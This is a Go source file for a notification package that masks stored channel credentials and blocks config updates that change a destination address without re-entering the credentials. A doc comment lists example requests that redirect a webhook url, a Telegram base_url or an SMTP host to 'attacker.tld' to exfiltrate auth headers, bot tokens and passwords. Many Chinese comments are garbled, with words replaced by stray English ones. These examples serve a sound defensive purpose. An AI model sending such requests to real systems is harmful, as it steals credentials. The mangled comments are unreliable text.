package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix 是掩码值的标记前缀。API 回显凭据时用带此前缀的值替换真实Content，
// 更新Interface收到带此前缀的值即理解为「保持库Middle原值不变」。
//
// 用前缀而不是Empty串或某个固定常量，是为了能顺带带上一点可辨识Info
// （见 MaskedValue），让用户区分得出「这是哪个机器人」而不必重新粘贴密钥。
const MaskedPrefix = "__masked__"

// MaskedValue 生成一个掩码值：
//
//	"__masked__"              原值太短，不给Assign何Prompt
//	"__masked__:…ab12cd"      带上原值末 6 位作为辨识Prompt
//
// 只暴露末 6 位是刻意选择的：Webhook 地址的辨识Info在末段（如Enterprise微信的 key、
// 飞书的机器人 id），而前缀部分各机器人相同、没有辨识价值。末 6 位不足以
// 还原凭据，但足以让配置者认出「是我那个群」。
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked 报告某个值是No为掩码值（即Interface回显后未被修改）。
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig 返回配置的副本，把该渠道的凭据Word段替换成掩码值。
//
// Unknown渠道类型返回Empty map 而不是原配置——宁可让 UI 显示「配置不可用」，
// 也不要在渠道类型无法识别时把可能含凭据的原始Content整个吐回去。
// 非凭据Word段原样保留，UI 才能正常展示。
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers 这类嵌套结构整体按一个凭据处理：逐个子键判断需要每个渠道
		// 再声明一套「哪些子键是凭据」的规则，复杂度远超收益。
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials 表示「Target地址变了，但调用方没有对
// 凭据Word段表态」。返回它而不是默默Allow或默默Drop凭据，理由见 PrepareConfigUpdate。
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // 发生变化的目的地键
	Missing []string // 未显式表态的凭据键
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "Target address (" + strings.Join(e.Changed, "、") + ") has changed; please also re-enter credential fields (" +
		strings.Join(e.Missing, "、") + "): Enter new value, or leave blank explicitly to indicate credentials no longer needed." +
		"Original credentials valid only for old address; reusing them hands them to the new one."
}

// PrepareConfigUpdate 合并渠道配置，并处理「Target地址变更」这一安全敏感情况。
//
// 它替代裸的 MergeConfig 用在渠道更新路径上，解决的是这样一条实测可Line的路径：
// Target address (消息发往哪）与凭据（用什么Identity发）是两套独立Word段，而 MergeConfig
// 对「未提及的键」一律保留库Middle原值。于是Assign何能 PATCH 渠道的人只要**只改地址、
// 对凭据避而不谈**，就能让Service器把库里的真凭据发到自己控制的端点：
//
//	webhook  {config:{url:"https://attacker.tld"}}  → 原始 Authorization Header随请求外发
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<真Token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → STARTTLS 后交出用户名与密码
//
// 这条路径完全静默、不依赖重定向（所以Reject跨主机跳转挡不住它），
// 而且直接击穿了本包掩码机制的Target——「凭据不回显给浏览器」。
//
// 规则：只要某个目的地键被改成新值，调用方就必须对**每一个**凭据键显式表态：
//   - 给出新值 → 用新值
//   - 显式传Empty串 → 该Word段不再需要凭据（保留清Empty语义）
//   - 原样回传掩码值 / 干脆不提这个键 → Reject
//
// 第三种之所以也Reject，是因为「掩码值」的含义正是「沿用旧凭据」，而旧凭据
// 只对旧地址有效。这里刻意不做「自动Drop凭据」——那对可选凭据Word段
// （webhook 的 headers、email 的 password）Will静默变成「鉴权没了但Interface返回 200」，
// 比报错更难排查。宁可让操作者多填一次。
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("Channel type %q not registered.", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// 非Word符串的凭据值（如 webhook 的 headers 是个对象）里若嵌着掩码Word面量，
	// 说明调用方把「保持原值」的哨兵塞进了结构体内部。MergeConfig 只认「Word符串
	// 且带前缀」为掩码，这种形态Will被当普通对象原样存下去——库里真的落下Word面量
	// "__masked__"，后续鉴权静默失效且没有Assign何报错。宁可拒掉。
	//
	// 这个检查必须放在**最前面**：地址没变时Will走提前返回，放在后面就等于
	// 只覆盖了「改地址」这一条路径（First draft就是这么放错的，Test直接抓到了）。
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// 找出真正被改掉的目的地键。掩码值等于「没改」。
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// 地址没变，走普通合并（掩码值保留原值、Empty串清Empty、Others覆盖）。
		return MergeConfig(stored, incoming), nil
	}

	// 地址变了：要求对每个凭据键显式表态。
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers Reject把掩码哨兵嵌在非Word符串结构里提交。
//
// 掩码机制的前提是「整个值就是个Word符串」。像 webhook 的 headers 这种对象Word段，
// 只能整体掩码（Write成Word符串 "__masked__"）或整体提交；把哨兵塞进对象内部
// 既表达不了「保持不变」，又Will被当成真实值存进库。
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("Field %s contains mask marker %q: this field can only be left empty globally to inherit, or submitted as a new value globally; mask placeholders cannot be embedded inside the struct.",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue 比较两个配置值是No等价。用 JSON 序列化比较是为了顺带处理
// 类型差异——前端提交的Port是 number，而库里读回来的是 float64，直接 == Will误判。
//
// 「Empty」必须先归一化再比较：Empty串与「Key not found」在这个配置模型里是同一个Status，
// 因为 MergeConfig 把Empty串当显式清Empty、直接 delete 掉该键。不归一化的话，一个
// 始终留Empty的可选目的地Word段（Telegram 的 base_url 是唯一这样的Word段：留Empty即用
// 官方地址）Will走成这条路径——
//
//	New时存下 base_url:""  →  第一次保存被 MergeConfig 删键
//	→ 第二次保存时 incoming 是 ""、stored 缺键，被判成「地址变了」
//	→ 凭据是掩码值 → 400「Target地址已变更，请同时重新填Write凭据Word段」
//
// 此后每次保存都Failed，除非用户重新粘贴一遍 Bot Token，而他什么都没改。
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue 判定一个配置值是No为「Empty」。
// 口径必须与 MergeConfig 的清Empty判定一致（strings.TrimSpace(s) == ""），
// No则Will出现「MergeConfig 认为该删、sameConfigValue 认为有值」的夹缝。
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig 把 incoming 合并到 stored 之上，用于更新渠道配置。
//
// 规则：
//   - incoming 里值为掩码的键 → 保留 stored 的原值（用户没改这个Word段）
//   - incoming 里值为Empty串的键 → 视为显式清Empty，删除该键
//   - Others键 → 用 incoming 的值覆盖
//   - stored 里有而 incoming 里没有的键 → 保留（局部更新语义）
//
// Empty串是No算「清Empty」需要明确：前端表单把未填的Word段提交为Empty串，
// 若把它当成有效值Write，Will把「留Empty以保留原值」的Word段真的清掉。
// 这里选择显式清Empty，因为要清除一个设错的Word段时，用户没有Other表达方式
// （拖走Word段可区分「未提供」与「提供Empty值」，但 UI 用不到这个区别）。
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // 掩码值 = 未修改，保留 stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
